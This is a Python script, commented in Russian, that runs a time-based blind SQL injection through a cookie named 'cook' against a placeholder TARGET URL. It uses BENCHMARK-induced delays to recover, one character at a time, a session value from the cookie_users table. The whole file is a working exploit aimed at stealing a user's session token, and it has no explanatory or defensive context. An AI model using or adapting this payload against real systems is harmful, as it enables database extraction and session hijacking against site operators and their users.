import time
import requests

url = "http://TARGET"

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 8.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/557.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
}
 

DELAY_THRESHOLD = 1.5
#Перебор с колонке session из таблицы cookie_users 4 строчка
for number in range(1, 129):
    cookies = {
        "cook": f"' OR IF(ASCII(SUBSTRING((SELECT session FROM cookie_users LIMIT 3, 1), 33, 1)) ={number},(SELECT BENCHMARK(5000000,MD5('x'))),0)='"  
    }
    
    start_time = time.perf_counter()
    try:
        response = requests.get(url, headers=headers, cookies=cookies, timeout=10)
        elapsed = time.perf_counter() - start_time
        
        if elapsed >= DELAY_THRESHOLD:
            print(f"[!] Найдена задержка на номере: {number} (время ответа: {elapsed:.2f} сек.)")
            
    except requests.exceptions.Timeout:
  
        print(f"[!] Таймаут (>10 сек.) на номере: {number}")
    except requests.exceptions.RequestException as e:
        print(f"Ошибка сети на номере {number}: {e}")

print("Проверка завершена.")
